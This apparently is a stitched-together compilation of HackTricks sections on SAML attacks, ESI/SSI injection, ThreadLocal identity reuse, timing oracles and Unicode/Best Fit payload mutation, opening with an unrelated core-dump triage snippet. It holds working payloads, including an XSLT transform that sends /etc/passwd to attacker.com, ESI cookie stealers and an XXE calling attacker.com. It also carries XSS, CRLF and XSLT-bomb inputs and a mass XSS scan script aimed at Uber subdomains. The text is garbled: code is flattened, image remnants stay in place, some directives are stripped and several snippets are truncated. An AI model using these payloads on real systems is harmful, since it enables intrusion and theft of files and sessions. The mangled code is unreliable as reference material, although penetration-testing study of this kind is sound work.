For post-exploitation triage, correlate durable artifacts with packet-engine failures rather than treating a restart as the verdict. The public exploitation chain wrote `/var/vpn/theme/x.php`; Bishop Fox also observed `nsppe` signal 10/11 entries, `pitboss` restart messages, and attacker-controlled `PrefixList` markers retained in `NSPPE-*` cores.

```bash
find /var/core -name 'NSPPE-*' grep -Ei 'nsppe:.*signal (10|11)|pitboss.*unexpectedly died' /var/log/ns.log zgrep -Ei 'nsppe:.*signal (10|11)|pitboss.*unexpectedly died' /var/log/ns.log*.gz find /var/vpn/theme -type f
```

Search every boot-specific directory under `/var/core`, not only `/var/core/1`. A failed exploit may restart only `nsppe` without rebooting the OS, so uptime or a brief network interruption cannot distinguish …

> Source: HackTricks

---

## Token Recipient Confusion / Service Provider Target Confusion <a href="#token-recipient-confusion" id="token-recipient-confusion"></a>

Token Recipient Confusion and Service Provider Target Confusion involve checking whether the **Service Provider correctly validates the intended recipient of a response**. In essence, a Service Provider should reject an authentication response if it was meant for a different provider. The critical element here is the **Recipient** field, found within the **SubjectConfirmationData** element of a SAML Response. This field specifies a URL indicating where the Assertion must be sent. If the actual recipient does not match the intended Service Provider, the Assertion should be deemed invalid.

> Source: HackTricks

---

## Token Recipient Confusion / Service Provider Target Confusion <a href="#token-recipient-confusion" id="token-recipient-confusion"></a> — **How It Works**

For a SAML Token Recipient Confusion (SAML-TRC) attack to be feasible, certain conditions must be met. Firstly, there must be a valid account on a Service Provider (referred to as SP-Legit). Secondly, the targeted Service Provider (SP-Target) must accept tokens from the same Identity Provider that serves SP-Legit. The attack process is straightforward under these conditions. An authentic session is initiated with SP-Legit via the shared Identity Provider. The SAML Response from the Identity Provider to SP-Legit is intercepted. This intercepted SAML Response, originally intended for SP-Legit, is then redirected to SP-Target. Success in this attack is measured by SP-Target accepting the Assertion, granting access to resources under the same account name used for SP-Legit. ```python # Example to simulate interception and redirection of SAML Response def intercept_and_redirect_saml_response(saml_response, sp_target_url): """ Simulate the interception of a SAML Response intended for SP-Legit and its redirection to SP-Target. Args: - saml_response: The SAML Response intercepted (in string format). - sp_target_url: The URL of the SP-Target to which the SAML Response is redirected. …
```

> Source: HackTricks

---

## Unterminated / unquoted SAML attribute overread (IdP parser bugs)

Some SAML IdP implementations use **custom XML parsers** for `AuthnRequest` attributes and try to recover from malformed XML instead of rejecting it. A recurring bug class is that **quoted** attribute values stop correctly, but the **error-recovery path for unquoted values** only stops on a literal space, `>` or `NUL`. That lets attackers make the parser **over-consume later XML** and, in the worst case, **read past the request buffer**. This is especially interesting when the parsed fields are later **reflected** into: - cookies - logs - redirect parameters - debugging/error responses

> Source: HackTricks

---

## DoS variant

Also try **incomplete attributes** such as:

```xml
<samlp:AuthnRequest ID=
```

The same parser weakness that gives an overread can also crash the SAML processing worker.

> Source: HackTricks

---

## Escalating from parser confusion to overread

Useful heuristics when fuzzing SAML IdP parsers: - Keep the **high-level SAML requirements** valid somewhere in the document (for example `AuthnRequest`, closing tag, valid `Issuer`). - Corrupt the **low-level parser state** with an **unterminated opening tag** or an **unterminated attribute**. - Move required elements into **weird but still accepted locations** to satisfy semantic checks while the attribute scanner keeps reading. - Try payloads where the final attribute is left unterminated at the end of the request:

```xml
<samlp:AuthnRequest <saml:Issuer>test</saml:Issuer> </samlp:AuthnRequest> Version="2.0" ID="11" AssertionConsumerServiceURL=
```

If the parser later serializes that field into a cookie or redirect, decode the reflected value and check whether it contains bytes that were **not present in your request**.

> Source: HackTricks

---

## Quick detection idea

Send a base64-encoded `SAMLRequest` to the IdP endpoint and replace the separator after an unquoted attribute with a newline or tab. Then put another attribute or tag immediately after it.

```xml
<samlp:AuthnRequest Version="2.0" AssertionConsumerServiceURL=11 ID=22> <saml:Issuer>test</saml:Issuer> </samlp:AuthnRequest>
```

If the target behaves as if `AssertionConsumerServiceURL` were `11 ID=22` instead of only `11`, the parser is **not treating XML whitespace consistently** in its recovery path.

> Source: HackTricks

---

## Request-length shaping

These bugs often stop leaking at `NUL`, `>` or other control characters, so the leak may be short. Still, **varying the request length** can change which adjacent bytes are reached and turn a tiny overread into a useful **infoleak primitive** for pointer recovery / ASLR bypass preparation. In practice, small changes such as adding padding spaces inside the malformed `AuthnRequest` can move the leaked bytes to a more useful heap position.

> Source: HackTricks

---

## XML Signature Exclusion <a href="#xml-signature-exclusion" id="xml-signature-exclusion"></a>

**XML Signature Exclusion** tests how a SAML implementation behaves when the `Signature` element is absent. A vulnerable service may skip signature validation and accept altered assertion content. Do not treat a missing signature and a bad signature as equivalent tests. Some consumers reject a present-but-invalid signature but interpret a missing `Signature` as "nothing to verify" and continue. Compare a valid signed baseline, the same message with a corrupted `SignatureValue`, and a message with **every response- and assertion-level signature removed**. If only the last variant succeeds, the omission has bypassed the validator branch rather than defeating cryptographic verification. .png>)

> Source: HackTricks

---

## XML Signature Wrapping Attacks

In **XML Signature Wrapping attacks (XSW)**, adversaries exploit a vulnerability arising when XML documents are processed through two distinct phases: **signature validation** and **function invocation**. These attacks involve altering the XML document structure. Specifically, the attacker **injects forged elements** that do not compromise the XML Signature's validity. This manipulation aims to create a discrepancy between the elements analyzed by the **application logic** and those checked by the **signature verification module**. As a result, while the XML Signature remains technically valid and passes verification, the application logic processes the **fraudulent elements**. Consequently, the attacker effectively bypasses the XML Signature's **integrity protection** and **origin authentication**, enabling the **injection of arbitrary content** without detection. The following attacks are based on [**this methodology**](https://epi052.gitlab.io/notes-to-self/blog/2019-03-13-how-to-test-saml-a-methodology-part-two/) and [**this paper**](https://www.usenix.org/system/files/conference/usenixsecurity12/sec12-final91.pdf). Consult them for further details.

> Source: HackTricks

---

## Test every signed SAML message handler

Repeat verified-node and wrapping tests against `AuthnRequest`, `AttributeQuery` and `LogoutRequest`, not only login responses. A handler may validate a captured signed element nested inside an attacker-controlled outer request and then process the outer issuer, `NameID`, session index or query subject. Depending on the handler, this can disclose attributes or terminate another user's session.

> Source: HackTricks

---

## Verified-node binding and alternate protocol paths

After signature verification, trace the object returned by the verifier into status validation, assertion selection and identity extraction. If application code reparses the document or runs an independent XPath/DOM search, mutate duplicate IDs, repeated `Response`/`Assertion` nodes, element order, unexpected nesting and signed objects of the wrong type until the verifier and business logic select different nodes. A robust implementation rejects ambiguity and only exposes the exact verified element to the caller. Exercise **success and error responses separately**. A genuinely signed error `Response` must not authorize an assertion discovered elsewhere in the document; require `StatusCode=Success` on the same verified response and bind the accepted assertion to that response before consuming `NameID` or attributes.

> Source: HackTricks

---

## XSW #1

- **Strategy**: A new root element containing the signature is added. - **Implication**: The validator may get confused between the legitimate "Response -> Assertion -> Subject" and the attacker's "evil new Response -> Assertion -> Subject", leading to data integrity issues. .png>)

> Source: HackTricks

---

## XSW #2

- **Difference from XSW #1**: Utilizes a detached signature instead of an enveloping signature. - **Implication**: The "evil" structure, similar to XSW #1, aims to deceive the business logic post integrity check. .png>)

> Source: HackTricks

---

## XSW #3

- **Strategy**: An evil Assertion is crafted at the same hierarchical level as the original assertion. - **Implication**: Intends to confuse the business logic into using the malicious data. .png>)

> Source: HackTricks

---

## XSW #4

- **Difference from XSW #3**: The original Assertion becomes a child of the duplicated (evil) Assertion. - **Implication**: Similar to XSW #3 but alters the XML structure more aggressively. .png>)

> Source: HackTricks

---

## XSW #5

- **Unique Aspect**: Neither the Signature nor the original Assertion adhere to standard configurations (enveloped/enveloping/detached). - **Implication**: The copied Assertion envelopes the Signature, modifying the expected document structure. .png>)

> Source: HackTricks

---

## XSW #6

- **Strategy**: Similar location insertion as XSW #4 and #5, but with a twist. - **Implication**: The copied Assertion envelopes the Signature, which then envelopes the original Assertion, creating a nested deceptive structure. .png>)

> Source: HackTricks

---

## XSW #7

- **Strategy**: An Extensions element is inserted with the copied Assertion as a child. - **Implication**: This exploits the less restrictive schema of the Extensions element to bypass schema validation countermeasures, especially in libraries like OpenSAML. .png>)

> Source: HackTricks

---

## XSW #8

- **Difference from XSW #7**: Utilizes another less restrictive XML element for a variant of the attack. - **Implication**: The original Assertion becomes a child of the less restrictive element, reversing the structure used in XSW #7. .png>)

> Source: HackTricks

---

## XML round-trip

An XML implementation may parse or serialize a document before checking the in-memory signed structure. Ideally this round trip preserves the data, but parser differentials can make **the data validated by the signature differ from the data later processed by the application**. For example, check the following code:

```ruby
require 'rexml/document' doc = REXML::Document.new <<XML <!DOCTYPE x [ <!NOTATION x SYSTEM 'x">]><X><Z/><!--]]]> </X> XML puts "First child in original doc: " + doc.root.elements[1].name doc = REXML::Document.new doc.to_s puts "First child after round-trip: " + doc.root.elements[1].name
```

Running the program against REXML 3.2.4 or earlier would result in the following output instead:

```
First child in original doc: Y First child after round-trip: Z
```

This is how REXML saw the original XML document from the program above: .png>) And this is how it saw it after a round of parsing and serialization: .png>) For more information about the vulnerability and how to abuse it: - [https://mattermost.com/blog/securing-xml-implementations-across-the-web/](https://mattermost.com/blog/securing-xml-implementations-across-the-web/) - …

> Source: HackTricks

---

## Canonicalization-versus-application text differentials

Do not assume that a valid digest authenticates the string later used for account lookup. Build a legitimately signed baseline, inject **processing instructions**, **comments**, split text nodes, CDATA and mixed content at every position in `NameID` and identity-bearing attributes, and compare these four outputs: the referenced node, its canonical bytes, the signature library's verified-node output and the final application string. For example, a vulnerable `xml-crypto` integration treated processing-instruction data as text while canonicalizing, but the application's XML accessor ignored it:

```xml
<saml:NameID><?p not-an-?>admin@example.com</saml:NameID>
```

The signature layer therefore reconstructed the previously signed value `not-an-admin@example.com`, while authorization consumed `admin@example.com`. XML comments can create the inverse or a truncation differential when one layer joins text around the comment and another returns only one side; this becomes account takeover when the resulting value is used to link an external identity to an existing username or email. Useful mutations include: - Insert `` and `<?x data?>` before, inside and after every security-sensitive text …

> Source: HackTricks

---

## XSLT via SAML

For more information about XSLT go to: Extensible Stylesheet Language Transformations (XSLT) can be used for transforming XML documents into various formats like HTML, JSON, or PDF. It's crucial to note that **XSLT transformations are performed before the verification of the digital signature**. This means that an attack can be successful even without a valid signature; a self-signed or invalid signature is sufficient to proceed. Here you can find a **POC** to check for this kind of vulnerabilities, in the hacktricks page mentioned at the beginning of this section you can find for payloads. ```xml <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#"> ... <ds:Transforms> <ds:Transform> <xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform"> <xsl:template match="doc"> <xsl:variable name="file" select="unparsed-text('/etc/passwd')"/> <xsl:variable name="escaped" select="encode-for-uri($file)"/> <xsl:variable name="attackerUrl" select="'http://attacker.com/'"/> <xsl:variable name="exploitUrl" select="concat($attackerUrl,$escaped)"/> <xsl:value-of select="unparsed-text($exploitUrl)"/> </xsl:template> </xsl:stylesheet> </ds:Transform> </ds:Transforms> ... …
```

> Source: HackTricks

---

## Pre-authentication XSLT transform bombs

If the implementation forwards attacker-selected `ds:Transform` algorithms to `libxmlsec1`, an invalid or self-signed message can request XSLT during digest calculation. The following transform fragment recursively emits two branches per level, so depth `n` produces `2^n` leaf nodes; `n=27` attempts to create 134,217,728 nodes before signature rejection.

```xml
<ds:Transform Algorithm="http://www.w3.org/TR/1999/REC-xslt-19991116"> <xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"> <xsl:template match="/"><out><xsl:call-template name="d"> <xsl:with-param name="n" select="27"/> </xsl:call-template></out></xsl:template> <xsl:template name="d"><xsl:param name="n"/><xsl:choose> <xsl:when test="$n &gt; 0"> <xsl:call-template name="d"><xsl:with-param name="n" select="$n - 1"/></xsl:call-template> <xsl:call-template name="d"><xsl:with-param name="n" select="$n - 1"/></xsl:call-template> </xsl:when><xsl:otherwise><x/></xsl:otherwise> </xsl:choose></xsl:template> </xsl:stylesheet> </ds:Transform>
```

> Source: HackTricks

---

## Scaling tests for XML-signature DoS

Record peak RSS, CPU and latency while independently increasing request size, XML depth, `SignedInfo` depth, node count, references and transform recursion. Superlinear growth is exploitable because parsing and reference transforms happen before authentication. One canonicalization flaw deep-copied a subtree at each nested node, producing `O(depth^2)` allocation; an approximately 60 KB invalid SAML request could drive the process to multiple gigabytes of heap. Defensive controls should reject XSLT and allowlist the required canonicalization, digest and transform algorithms; limit HTTP body size, XML depth/nodes and reference count; and enforce worker CPU, memory and execution-time limits. Apply limits before or inside canonicalization rather than only after signature verification.

> Source: HackTricks

---

## XSS in Logout functionality

The original research can be accessed through [this link](https://blog.fadyothman.com/how-i-discovered-xss-that-affects-over-20-uber-subdomains/). During the process of directory brute forcing, a logout page was discovered at:

```
https://carbon-prototype.uberinternal.com:443/oidauth/logout
```

Upon accessing this link, a redirection occurred to:

```
https://carbon-prototype.uberinternal.com/oidauth/prompt?base=https%3A%2F%2Fcarbon-prototype.uberinternal.com%3A443%2Foidauth&return_to=%2F%3Fopenid_c%3D1542156766.5%2FSnNQg%3D%3D&splash_disabled=1
```

This revealed that the `base` parameter accepts a URL. Considering this, the idea emerged to substitute the URL with `javascript:alert(123);` in an attempt to initiate an XSS (Cross-Site Scripting) attack.

> Source: HackTricks

---

## Mass Exploitation

[From this research](https://blog.fadyothman.com/how-i-discovered-xss-that-affects-over-20-uber-subdomains/): The [**SAMLExtractor**](https://github.com/fadyosman/SAMLExtractor) tool was used to analyze subdomains of `uberinternal.com` for domains utilizing the same library. Subsequently, a script was developed to target the `oidauth/prompt` page. This script tests for XSS (Cross-Site Scripting) by inputting data and checking if it's reflected in the output. In cases where the input is indeed reflected, the script flags the page as vulnerable. ```python import requests import urllib3 urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning) from colorama import init ,Fore, Back, Style init() with open("/home/fady/uberSAMLOIDAUTH") as urlList: for url in urlList: url2 = url.strip().split("oidauth")[0] + "oidauth/prompt?base=javascript%3Aalert(123)%3B%2F%2FFady&return_to=%2F%3Fopenid_c%3D1520758585.42StPDwQ%3D%3D&splash_disabled=1" request = requests.get(url2, allow_redirects=True,verify=False) doesit = Fore.RED + "no" if ("Fady" in request.content): doesit = Fore.GREEN + "yes" print(Fore.WHITE + url2) print(Fore.WHITE + "Len : " + str(len(request.content)) + " Vulnerable …
```

> Source: HackTricks

---

## XXE

If you don't know which kind of attacks are XXE, please read the following page: SAML Responses are **deflated and base64 encoded XML documents** and can be susceptible to XML External Entity (XXE) attacks. By manipulating the XML structure of the SAML Response, attackers can attempt to exploit XXE vulnerabilities. Here’s how such an attack can be visualized:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE foo [ <!ELEMENT foo ANY > <!ENTITY file SYSTEM "file:///etc/passwd"> <!ENTITY dtd SYSTEM "http://www.attacker.com/text.dtd" >]> <samlp:Response ... ID="_df55c0bb940c687810b436395cf81760bb2e6a92f2" ...> <saml:Issuer>...</saml:Issuer> <ds:Signature ...> <ds:SignedInfo> <ds:CanonicalizationMethod .../> <ds:SignatureMethod .../> <ds:Reference URI="#_df55c0bb940c687810b436395cf81760bb2e6a92f2">...</ds:Reference> </ds:SignedInfo> <ds:SignatureValue>...</ds:SignatureValue> [...]
```

> Source: HackTricks

---

## SAML Overview

**Security Assertion Markup Language (SAML)** is an XML-based framework for exchanging assertions between an identity provider (IdP) and a service provider (SP). Assertions can carry authentication, attribute, and authorization-decision statements; the SAML 2.0 Web Browser SSO profile is commonly used to establish an SP session after the IdP authenticates the user.

> Source: HackTricks

---

## Comparison between SAML and OAuth

- **SAML 2.0** defines assertions, protocols, bindings, and profiles, including browser SSO. Messages and assertions are XML. - **OAuth 2.0** is an authorization framework for delegated access; it is not an authentication protocol and does not require JSON tokens. **OpenID Connect** adds an identity layer and authentication semantics on top of OAuth 2.0.

> Source: HackTricks

---

## SAML Request Example

Consider the scenario where a user requests access to a secure resource at [https://shibdemo-sp1.test.edu/secure/](https://shibdemo-sp1.test.edu/secure/). The SP identifies the lack of authentication and generates a SAML Request:

```
GET /secure/ HTTP/1.1 Host: shibdemo-sp1.test.edu ...
```

The raw SAML Request looks like this:

```xml
<?xml version="1.0"?> <samlp:AuthnRequest ... </samlp:AuthnRequest>
```

Key elements of this request include: - **AssertionConsumerServiceURL**: Specifies where the IdP should send the SAML Response post-authentication. - **Destination**: The IdP's address to which the request is sent. - **ProtocolBinding**: Defines the transmission method of SAML protocol messages. - **saml:Issuer**: Identifies the entity that initiated the request. Following request generation, the SP responds with a **302 redirect** to the IdP. For the HTTP-Redirect binding, `SAMLRequest` is DEFLATE-compressed, base64-encoded, and URL-encoded in the `Location` query string. `RelayState` is opaque state returned by the IdP; the SP must bind or validate it before using it as a post-login destination to avoid open redirects or state confusion.

> Source: HackTricks

---

## SAML Response Example

You can find a [full SAML response here](https://epi052.gitlab.io/notes-to-self/blog/2019-03-07-how-to-test-saml-a-methodology/). The key components of the response include: - **ds:Signature**: This section, an XML Signature, ensures the integrity and authenticity of the issuer of the assertion. The SAML response in the example contains two `ds:Signature` elements, one for the message and the other for the assertion. - **saml:Assertion**: This part holds information about the user's identity and possibly other attributes. - **saml:Subject**: It specifies the principal subject of all the statements in the assertion. - **saml:StatusCode**: Represents the status of the operation in response to the corresponding request. - **saml:Conditions**: Details conditions like the validity timing of the Assertion and the specified Service Provider. - **saml:AuthnStatement**: Confirms that the IdP authenticated the subject of the Assertion. - **saml:AttributeStatement**: Contains attributes describing the subject of the Assertion. Following the SAML Response, the process includes a 302 redirect from the IdP. This leads to a POST request to the Service Provider's Assertion Consumer Service (ACS) …

> Source: HackTricks

---

## XML Signatures

XML Signatures are versatile, capable of signing an entire XML tree or specific elements within it. They can be applied to any XML Object, not just Response elements. Below are the key types of XML Signatures:

> Source: HackTricks

---

## Basic Structure of XML Signature

An XML Signature has the following simplified structure; `KeyInfo` is optional, `Object` may repeat, and `SignedInfo` contains one or more `Reference` elements.

```xml
<Signature> <SignedInfo> <CanonicalizationMethod /> <SignatureMethod /> <Reference> <Transforms /> <DigestMethod /> <DigestValue /> </Reference> ... </SignedInfo> <SignatureValue /> <KeyInfo /> <Object /> </Signature>
```

Each `Reference` element signifies a specific resource being signed, identifiable by the URI attribute.

> Source: HackTricks

---

## Edge Side Inclusion

There is a problem **caching information or dynamic applications** as part of the content may have **varied** for the next time the content is retrieved. This is what **ESI** is used form, to indicate using ESI tags the **dynamic content that needs to be generated** before sending the cache version.\ If an **attacker** is able to **inject an ESI tag** inside the cache content, then, he could be able to i**nject arbitrary content** on the document before it's sent to the users.

> Source: HackTricks

---

## ESI + XSLT = XXE

It's possible to use **`eXtensible Stylesheet Language Transformations (XSLT)`** syntax in ESI just by indicating the param **`dca`** value as **`xslt`**. Which might allow to abuse **XSLT** to create and abuse a XML External Entity vulnerability (XXE):

```xml
<esi:include src="http://host/poc.xml" dca="xslt" stylesheet="http://host/poc.xsl" />
```

XSLT file:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?> <!DOCTYPE xxe [<!ENTITY xxe SYSTEM "http://evil.com/file" >]> <foo>&xxe;</foo>
```

Check the XSLT page:

> Source: HackTricks

---

## ESI Detection

The following **header** in a response from the server means that the server is using ESI:

```
Surrogate-Control: content="ESI/1.0"
```

If you can't find this header, the server **might be using ESI anyways**.\ A **blind exploitation approach can also be used** as a request should arrive to the attackers server:

```javascript
// Basic detection hello // If previous is reflected as "hello", it's vulnerable // Blind detection <esi:include src=http://attacker.com> // XSS Exploitation Example <esi:include src=http://attacker.com/XSSPAYLOAD.html> // Cookie Stealer (bypass httpOnly flag) <esi:include src=http://attacker.com/?cookie_stealer.php?=$(HTTP_COOKIE)> // Introduce private local files (Not LFI per se) <esi:include src="supersecret.txt"> // Valid for Akamai, sends debug information in the response <esi:debug/>
```

> Source: HackTricks

---

## Add Header

- Add header in forced request

```xml
<esi:include src="http://example.com/asdasd"> <esi:request_header name="User-Agent" value="12345"/> </esi:include>
```

- Add header in response (useful to bypass "Content-Type: text/json" in a response with XSS)

```bash
# Check the number of url_decode to know how many times you can URL encode the value
```

> Source: HackTricks

---

## Akamai debug

This will send debug information included in the response:

```xml
<esi:debug/>
```

> Source: HackTricks

---

## Bypass client XSS protection

```xml
x=<esi:assign name="var1" value="'cript'"/><s<esi:vars name="$(var1)"/>>alert(/Chrome%20XSS%20filter%20bypass/);</s<esi:vars name="$(var1)"/>> Use to bypass WAFs: <script>alert(1)</script> <img+src=x+onerror=alert(1)>
```

> Source: HackTricks

---

## CRLF in Add header (**CVE-2019-2438)**

```xml
<esi:include src="http://example.com/asdasd"> <esi:request_header name="User-Agent" value="12345 Host: anotherhost.com"/> </esi:include>
```

> Source: HackTricks

---

## Private Local File

Do not confuse this with a "Local File Inclusion":

```html
<esi:include src="secret.txt">
```

> Source: HackTricks

---

## Steal Cookie

- Remote steal cookie

```xml
<esi:include src=http://attacker.com/$(HTTP_COOKIE)> <esi:include src="http://attacker.com/?cookie=$(HTTP_COOKIE{'JSESSIONID'})" />
```

- Steal cookie HTTP_ONLY with XSS by reflecting it in the response:

```bash
# This will reflect the cookies in the response # Reflect XSS (you can put '"><svg/onload=prompt(1)>' URL encoded and the URL encode eveyrhitng to send it in the HTTP request) # It's possible to put more complex JS code to steal cookies or perform actions
```

> Source: HackTricks

---

## XSS

The following ESI directive will load an arbitrary file inside the response of the server

```xml
<esi:include src=http://attacker.com/xss.html>
```

> Source: HackTricks

---

## Server Side Inclusion Basic Information

**(Introduction taken from** [**Apache docs**](https://httpd.apache.org/docs/current/howto/ssi.html)**)** SSI (Server Side Includes) are directives that are **placed in HTML pages, and evaluated on the server** while the pages are being served. They let you **add dynamically generated content** to an existing HTML page, without having to serve the entire page via a CGI program, or other dynamic technology.\ For example, you might place a directive into an existing HTML page, such as: `` And, when the page is served, this fragment will be evaluated and replaced with its value: `Tuesday, 15-Jan-2013 19:28:54 EST` The decision of when to use SSI, and when to have your page entirely generated by some program, is usually a matter of how much of the page is static, and how much needs to be recalculated every time the page is served. SSI is a great way to add small pieces of information, such as the current time - shown above. But if a majority of your page is being generated at the time that it is served, you need to look for some other solution. You can infer the presence of SSI if the web application uses files with the extensions**`.shtml`, `.shtm` or `.stm`**, but it's not only the …

> Source: HackTricks

---

## Check

```javascript
// Document name // Date // File inclusion // Including files (same directory) // CGI Program results // Including virtual files (same directory) // Modification date of a file // Command exec // Command exec // Reverse shell // Print all variables // Setting variables
```

> Source: HackTricks

---

## Root Cause

Handlers similar to the following only overwrite the thread-local identity when the custom header is present, so the previous request's context survives:

```java
public boolean handleMessage(SOAPMessageContext ctx) { if (!outbound) { SOAPHeader hdr = ctx.getMessage().getSOAPPart().getEnvelope().getHeader(); SOAPHeaderElement e = findHeader(hdr, subjectName); if (e != null) { SubjectHolder.setSubject(unmarshal(e)); } } return true; }
```

> Source: HackTricks

---

## TL;DR

- Some middleware chains store the authenticated `Subject`/`Principal` inside a static `ThreadLocal` and only refresh it when a proprietary SOAP header arrives. - Because WebLogic/JBoss/GlassFish recycle worker threads, dropping that header causes the last privileged `Subject` processed by the thread to be silently reused. - Hammer the vulnerable endpoint with header-less but well-formed SOAP bodies until a reused thread grants you the stolen administrator context. - 2025 HID ActivID/IASP (HID-PSA-2025-002) is a real-world instance: JAX-WS handler caches a `SubjectHolder` `ThreadLocal`, letting unauthenticated SOAP calls inherit the identity set by previous console/SSP requests.

> Source: HackTricks

---

## Validating the Bug

- Attach JDWP (`-agentlib:jdwp=transport=dt_socket,server=y,address=5005,suspend=n`) or similar debugging hooks to watch the `ThreadLocal` contents before and after each call, confirming that an unauthenticated request inherited a prior administrator `Subject`. - In production appliances you can also instrument with JFR or BTrace to dump `SubjectHolder.getSubject()` per request, verifying header-less reuse.

> Source: HackTricks

---

## Basic Information

The goal of a timing attack is to answer difficult questions or discover hidden functionality by **measuring consistent response-time differences between almost identical requests**. Traditionally this was very hard because the interesting server-side signal was drowned in network jitter and server noise. However, after the [**single-packet / synchronized-request techniques**](race-condition.md#http-2-single-packet-attack-vs.-http-1.1-last-byte-synchronization), it became practical to remove most transport noise from the equation and isolate tiny **server-side timing deltas**. This page is focused on **server-side web timing oracles**. For **browser-side / cross-origin timing leaks** check [XS-Search / XS-Leaks](xs-search/README.md).

> Source: HackTricks

---

## Reverse Proxy Misconfigurations

Timing is especially powerful for finding **scoped SSRFs** and other reverse-proxy mistakes where the application behaves the same externally, but the backend does extra work only for allowed destinations. Just checking the time difference when an **allowed domain** is used versus when a **disallowed domain** is used can reveal that you found an open proxy even if the HTTP response looks identical. A very practical pattern is: - First request to `foo.example.com` is slower because of **DNS resolution**. - Second request to the same hostname is faster because of **DNS caching**. - Invalid labels or non-whitelisted suffixes may be rejected faster, giving you a baseline for **input validation** versus **actual outbound resolution**. Once a scoped open proxy is discovered, you can often pivot into: - **Finding internal targets** by replaying known subdomains or internal naming patterns through the proxy. - **Firewall bypass** by reaching restricted subdomains through the proxy path instead of from the Internet. - **Hidden destination discovery** when some internal-only names never resolve publicly but still produce a timing delta through the proxy. - **Front-end rule bypass** when a …

> Source: HackTricks

---

## Server-Side Injection Oracles

Timing is also useful for vulnerabilities where the application **parses attacker-controlled data server-side**, but the error or output is redacted. - **Blind JSON injection**: if a payload that becomes valid/invalid JSON changes the response time, something downstream is probably parsing it even if the error message is masked. - **Blind server-side parameter pollution**: payloads using duplicated parameters, `%26`, `%23`, or delimiter confusion may alter an internal request. Even if the downstream response is hidden, the extra parsing / error-handling work can still leak via timing. - **Classic sleep-based bugs** are only one case. Timing also helps with injections that do **not** give you a direct `sleep()` primitive but still take different code paths. Once you confirm that timing is exposing internal parsing, move to the more specific exploitation pages instead of overloading this one:

> Source: HackTricks

---

## Useful Tooling

- **Param Miner**: good for timing-based discovery of hidden parameters/headers and for proxy-oriented timing checks. - **Turbo Intruder**: the timing templates alternate request order, repeat paired probes many times, and let you use cache-busting payloads such as `$randomplz` when needed. - **Burp Repeater - Send group in parallel**: great for quick proof-of-concept testing when you already know the two branches you want to compare. - **PacketSprinter**: useful when you want a UI around grouped parallel HTTP/2 requests and an easier way to compare synchronized responses side by side.

> Source: HackTricks

---

## Emoji injection

Back-ends sometimes behave weirdly when they **receive emojis**. That's what happened in [this writeup](https://medium.com/@fpatrik/how-i-found-an-xss-vulnerability-via-using-emojis-7ad72de49209) where the researcher managed to achieve XSS with a payload such as `img src=x onerror=alert(document.domain)//`. In that case, the server removed malicious characters and then **converted the UTF-8 string from Windows-1252 to UTF-8** (input/convert encoding mismatch). This did not immediately generate a proper `<`, just a weird Unicode quote-like character: `‹`. Then the output was **converted again from UTF-8 to ASCII**. This second conversion normalized `‹` into `<`, making the payload executable:

```php
<?php $a = "＜img src=x onerror=alert(document.domain)//"; echo mb_convert_encoding($a, 'UTF-8', 'Windows-1252'); # outputs: â€¹img src=x onerror=alert(document.domain)// # Then if the output is converted to ASCII: echo iconv('UTF-8', 'ASCII//TRANSLIT', mb_convert_encoding($a, 'UTF-8', 'Windows-1252')); # outputs: <img src=x onerror=alert(document.domain)// ?>
```

> Source: HackTricks

---

## SQL Server Best Fit / implicit conversion

Microsoft SQL Server adds another dangerous post-validation transform: **implicit conversion from Unicode strings to narrow non-UTF code pages** (`char`, `varchar`, `text`, or non-Unicode string literals). Instead of rejecting unsupported characters, SQL Server can silently apply **Windows Best Fit mapping** and mutate Unicode lookalikes into ASCII metacharacters.

> Source: HackTricks

---

## Best Fit payload mutation

Example: **FULLWIDTH LESS-THAN SIGN** `＜` (`U+FF1C`) can become ASCII `<` when inserted into a narrow column:

```sql
CREATE TABLE worstfit_demo ( narrow VARCHAR(20) COLLATE French_CI_AS, wide NVARCHAR(20) COLLATE French_CI_AS ); INSERT INTO worstfit_demo VALUES (N'＜', N'＜'); SELECT narrow, wide FROM worstfit_demo; -- narrow => < -- wide => ＜
```

This is not Unicode normalization in the standard sense; it is **Windows code-page Best Fit conversion** during SQL Server storage/conversion.

> Source: HackTricks

---

## Case-insensitive collation collisions

Default SQL Server collations are often case-insensitive, so equality and pattern matching can collide:

```sql
SELECT IIF('abc' = 'ABC', 1, 0); -- 1 SELECT 'ok' WHERE 'abc' LIKE 'ABC'; -- ok
```

Don't assume usernames, API keys, role names, object IDs, or allow/deny-list checks are case-sensitive unless the relevant column/query uses a **binary or explicit case-sensitive collation**.

> Source: HackTricks

---

## Dangerous conditions

Look for combinations such as: - Columns using **`varchar` / `char` / `text`** - Non-UTF collations / code pages such as CP1252 (`iso_1` in metadata) - **Implicit conversion** from `nvarchar` to `varchar` - Dynamic SQL using **non-Unicode literals** like `'payload'` instead of `N'payload'` - Security-sensitive comparisons under **case-insensitive collations** such as `*_CI_*` Useful recon queries:

```sql
SELECT SERVERPROPERTY('Collation'); SELECT DATABASEPROPERTYEX(DB_NAME(), 'Collation'); SELECT COLUMN_NAME, DATA_TYPE, CHARACTER_SET_NAME, COLLATION_NAME FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME = 'target_table';
```

> Source: HackTricks

---

## Non-Unicode literal pitfall

In SQL Server, `'text'` is a **non-Unicode literal by default**, even when inserted into an `NVARCHAR` column. Use the `N` prefix for wide strings:

```sql
INSERT INTO t VALUES ('＜'); -- converted before assignment INSERT INTO t VALUES (N'＜'); -- preserved in NVARCHAR, still mutated in VARCHAR
```

This matters in **stored procedures**, **dynamic SQL**, and any code path that concatenates attacker-controlled strings into SQL statements.

> Source: HackTricks

---

## Path traversal / LFI after DB storage

If filenames are stored in narrow MSSQL columns and later reused to build filesystem paths, Unicode dots and slash/backslash lookalikes can turn into traversal sequences:

```sql
CREATE TABLE worstfity ( id SMALLINT, file_name VARCHAR(50) COLLATE French_CI_AS ); INSERT INTO worstfity VALUES (45, N'．．∖．．∖．．∖Windows∖win.ini'); SELECT file_name FROM worstfity WHERE id = 45; -- ..\..\..\Windows\win.ini
```

The filter may only see the Unicode version, while the application later consumes the **mutated** Windows path from the database.

> Source: HackTricks

---

## Stored XSS after DB storage

